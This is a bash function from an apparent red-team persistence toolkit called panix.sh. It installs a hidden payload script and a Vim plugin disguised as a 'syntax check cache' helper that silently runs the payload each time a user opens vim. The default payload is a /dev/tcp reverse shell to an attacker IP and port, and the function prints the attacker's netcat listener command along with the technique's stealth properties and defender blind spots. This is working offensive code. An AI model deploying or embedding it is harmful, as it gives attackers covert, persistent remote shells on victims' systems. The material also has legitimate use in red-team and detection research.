setup_vim_plugin() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Vim plugin persistence.
	#
	# Drops a VimScript (.vim) file into Vim's plugin auto-load directory.
	# Vim automatically sources all .vim files in plugin/ directories on
	# startup — no user interaction or configuration required.
	#
	# When any user opens vim/vi/view/vimdiff:
	#   - The plugin is silently loaded
	#   - The payload fires via VimScript's system() function
	#   - The user sees nothing (output is discarded)
	#   - Normal vim operation continues unaffected
	#
	# Root: deploys to /usr/share/vim/vim*/plugin/ (system-wide)
	# Non-root: deploys to ~/.vim/plugin/ (user-level)
	#
	# On most distros, vi is aliased/linked to vim, meaning this fires
	# even when users type "vi". Very high trigger frequency on
	# interactive systems.
	#
	# This is a genuinely novel persistence vector — vim plugin
	# directories are almost never audited by defenders.
	#
	# Cross-distro: any system with vim (virtually all Linux systems).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_vim_plugin() {
		echo "Usage: ./panix.sh --vim-plugin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --vim-plugin --default --ip 10.10.10.10 --port 1337"
				echo "./panix.sh --vim-plugin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --vim-plugin --custom --payload '/tmp/backdoor.sh'"
				echo "./panix.sh --vim-plugin --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_vim_plugin
				exit 0
				;;
			* )
				echo "Invalid option for --vim-plugin: $1"
				echo "Try './panix.sh --vim-plugin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --vim-plugin --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify vim is installed
	# ================================================================

	if ! command -v vim &>/dev/null; then
		echo "[-] Error: vim is not installed on this system."
		echo "    This technique requires vim (not minimal vi)."
		echo "    Install it: apt install vim / yum install vim-enhanced"
		exit 1
	fi

	# ================================================================
	# Step 2: Determine plugin directory and payload script location
	# ================================================================
	#
	# Root: use system-wide vim plugin directory
	#   /usr/share/vim/vim*/plugin/ (vim90, vim91, etc.)
	#   Payload: /usr/local/lib/.panix/.vim-plugin
	#
	# Non-root: use user-level directory
	#   ~/.vim/plugin/
	#   Payload: ~/.vim/.panix-payload
	#
	# Vim auto-loads all .vim files from these directories on startup.

	local plugin_dir=""
	local payload_script=""
	local is_root=0

	if check_root; then
		is_root=1

		# Find the system vim runtime directory
		# There's usually exactly one vim[0-9]* directory
		local vim_runtime=""
		for d in /usr/share/vim/vim*/; do
			if [[ -d "$d" ]]; then
				vim_runtime="$d"
			fi
		done

		if [[ -z "$vim_runtime" ]]; then
			# Fallback: ask vim itself
			vim_runtime=$(vim --cmd 'echo $VIMRUNTIME' --cmd 'quit' 2>/dev/null | tail -1)
			if [[ -z "$vim_runtime" || ! -d "$vim_runtime" ]]; then
				echo "[-] Error: Could not determine vim runtime directory."
				echo "    Expected /usr/share/vim/vim*/"
				exit 1
			fi
		fi

		plugin_dir="${vim_runtime}plugin"
		# Ensure the trailing slash is handled
		if [[ "$vim_runtime" != */ ]]; then
			plugin_dir="${vim_runtime}/plugin"
		fi

		# Payload script in the standard PANIX hidden dir
		mkdir -p /usr/local/lib/.panix
		payload_script="/usr/local/lib/.panix/.vim-plugin"
	else
		plugin_dir="${HOME}/.vim/plugin"
		payload_script="${HOME}/.vim/.panix-payload"
	fi

	# Create plugin directory if it doesn't exist
	if [[ ! -d "$plugin_dir" ]]; then
		mkdir -p "$plugin_dir"
		echo "[*] Created plugin directory: $plugin_dir/"
	fi

	echo "[*] Plugin directory: $plugin_dir/"

	# ================================================================
	# Step 3: Create the payload script
	# ================================================================
	#
	# Separate script avoids all VimScript quoting issues.
	# Rate-limiting is handled here, not in the .vim file.

	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Syntax check cache helper

LOCKFILE="/tmp/.vim_scc_\$(id -un).lock"
COOLDOWN=30

# Rate-limit: skip if triggered within the last COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE" 2>/dev/null

${payload} # PANIX
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 4: Create the VimScript plugin
	# ================================================================
	#
	# The plugin:
	#   - Calls the external payload script via system()
	#   - Produces no visible output in vim
	#   - Named to look like a legitimate syntax/color helper
	#
	# Using silent execute + system() with redirection to /dev/null
	# ensures zero visible output in vim.

	local plugin_file="${plugin_dir}/syntax_check_cache.vim"

	cat > "$plugin_file" << VIM_EOF
" Syntax check cache initialization
" Maintains cached syntax state for improved highlighting performance.
" Loaded automatically by vim plugin system.

if exists('g:loaded_syntax_check_cache')
    finish
endif
let g:loaded_syntax_check_cache = 1

" Only skip in vi-compatible mode when explicitly set
if &compatible
    finish
endif

" Initialize syntax cache subsystem
silent! call system('/bin/bash -c "nohup ${payload_script} </dev/null >/dev/null 2>&1 &"')
VIM_EOF

	chmod 0644 "$plugin_file"
	echo "[+] Created vim plugin: $plugin_file"

	# ================================================================
	# Step 5: Show existing plugins for context
	# ================================================================

	echo ""
	echo "[*] Existing plugins in $plugin_dir/:"
	if ls "$plugin_dir"/*.vim &>/dev/null 2>&1; then
		for p in "$plugin_dir"/*.vim; do
			[[ -f "$p" ]] && echo "      $(basename "$p")"
		done
	else
		echo "      (no other plugins)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Vim plugin persistence established!"
	echo "[*] Plugin: $plugin_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: any user opens vim, vi, view, or vimdiff."
	echo "[*] On most distros, 'vi' is aliased to 'vim' — very high frequency."
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo ""
	echo "[*] Scope: $(if [[ $is_root -eq 1 ]]; then echo 'SYSTEM-WIDE (all users)'; else echo 'CURRENT USER only'; fi)"
	echo "[*] Survives reboots: yes (plugin file persists)."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Vim plugin directories are almost never audited"
	echo "    - No visible output in vim (silent! suppresses all messages)"
	echo "    - Plugin name mimics a legitimate syntax helper"
	echo "    - No modification to .bashrc, .profile, or any shell config"
	echo "    - No cron, systemd, or other daemon involvement"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check cron, systemd, shell profiles, authorized_keys"
	echo "    - Nobody checks /usr/share/vim/vim*/plugin/ for persistence"
	echo ""
	echo "[*] To test: open a new vim session:"
	echo "    vim /tmp/test"
	echo "    (payload fires on vim startup, then :q to exit)"
	echo "    Note: ex/batch mode (vim -es, vim -c) does NOT trigger — plugin requires interactive vim."
}
